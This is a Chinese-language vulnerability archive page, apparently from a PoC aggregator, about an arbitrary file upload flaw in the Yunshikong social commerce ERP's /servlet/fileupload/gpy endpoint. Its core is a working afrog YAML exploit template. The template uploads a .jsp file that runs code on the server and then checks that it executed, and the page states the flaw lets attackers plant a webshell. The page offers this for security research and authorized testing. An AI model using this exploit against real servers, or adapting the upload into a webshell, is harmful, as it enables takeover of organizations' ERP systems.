---
title: 'yunshikong-erp-file-upload: 云时空ERP文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: yunshikong erp file upload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yunshikong-erp-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/yCCiPzPzWa1wRDMhv8sD9OIZmCTp1yH6VQmQPzBUFvnBTXN0_Tb0VJkhYZwdibHKxK3GAGIpg6kt_nkmiB3XsCYv81RxrP78N4bjBunG5Q
references:
- https://github.com/0day404/HV-2024-POC/blob/main/%E4%BA%91%E6%97%B6%E7%A9%BA%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E6%97%B6%E7%A9%BA/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8BERP%E7%B3%BB%E7%BB%9Fupdater.uploadStudioFile%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2363409.html
- https://github.com/admin772/POC/blob/main/%E4%BA%91%E6%97%B6%E7%A9%BA/%E4%BA%91%E6%97%B6%E7%A9%BA%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://blog.csdn.net/weixin_43167326/article/details/139975781
- https://cn-sec.com/archives/2282888.html
- https://github.com/zan8in/wy876-POC/blob/main/%E4%BA%91%E6%97%B6%E7%A9%BA/%E4%BA%91%E6%97%B6%E7%A9%BA%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E7%B3%BB%E7%BB%9Fonline%E5%AD%98%E5%9C%A8%E8%BA%AB%E4%BB%BD%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://www.sdphyy.cn/
---

# yunshikong-erp-file-upload: 云时空ERP文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yCCiPzPzWa1wRDMhv8sD9OIZmCTp1yH6VQmQPzBUFvnBTXN0_Tb0VJkhYZwdibHKxK3GAGIpg6kt_nkmiB3XsCYv81RxrP78N4bjBunG5Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yunshikong erp file upload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

云时空社会化商业ERP系统接口/servlet/fileupload/gpy存在任意文件上传漏洞，通过此漏洞，攻击者可上传webshell获取系统权限。app="云时空社会化商业ERP系统"

## PoC

```yaml
id: yunshikong-erp-file-upload

info:
  name: 云时空ERP文件上传
  author: laohuan12138
  severity: critical
  verified: true
  description: |
    云时空社会化商业ERP系统接口/servlet/fileupload/gpy存在任意文件上传漏洞，通过此漏洞，攻击者可上传webshell获取系统权限。
    app="云时空社会化商业ERP系统"
  reference:
    - https://github.com/wy876/wiki/blob/a6bcd102ae2ceb8a42f2ced7062f9fd937b1cec7/%E4%BA%91%E6%97%B6%E7%A9%BA%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md?plain=1#L10
  tags: yunshikong,fileupload
  created: 2024/01/04

set:
  r3: randomInt(40000, 44800)
  r4: randomInt(40000, 44800)
  randname: randomLowercase(6)
  fileth: year(0) + "-" + month(0) + "-" + day(0)
  q: replaceAll(fileth,"-0","-")
  rboundary: randomLowercase(8)
rules:
  r1:
    request:
      method: POST
      path: /servlet/fileupload/gpy
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{{randname}}.jsp\"\r\nContent-Type: application/octet-stream\r\n\r\n<% out.print({{r3}} * {{r4}});new java.io.File(application.getRealPath(request.getServletPath())).delete();%>\r\n------WebKitFormBoundary{{rboundary}}--\r\n"
    expression: response.status == 200

  r2:
    request:
      method: GET
      path: /uploads/pics/{{q}}/{{randname}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(string(r3 * r4)))
expression: r1() && r2()
```

独立文件：[`pocs/2025/2025_yunshikong-erp-file-upload-云时空erp文件上传.yaml`](../../pocs/2025/2025_yunshikong-erp-file-upload-云时空erp文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yunshikong-erp-file-upload.yaml
- https://github.com/0day404/HV-2024-POC/blob/main/%E4%BA%91%E6%97%B6%E7%A9%BA%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E6%97%B6%E7%A9%BA/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8BERP%E7%B3%BB%E7%BB%9Fupdater.uploadStudioFile%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2363409.html
- https://github.com/admin772/POC/blob/main/%E4%BA%91%E6%97%B6%E7%A9%BA/%E4%BA%91%E6%97%B6%E7%A9%BA%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://blog.csdn.net/weixin_43167326/article/details/139975781
- https://cn-sec.com/archives/2282888.html
- https://github.com/zan8in/wy876-POC/blob/main/%E4%BA%91%E6%97%B6%E7%A9%BA/%E4%BA%91%E6%97%B6%E7%A9%BA%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E7%B3%BB%E7%BB%9Fonline%E5%AD%98%E5%9C%A8%E8%BA%AB%E4%BB%BD%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://www.sdphyy.cn/
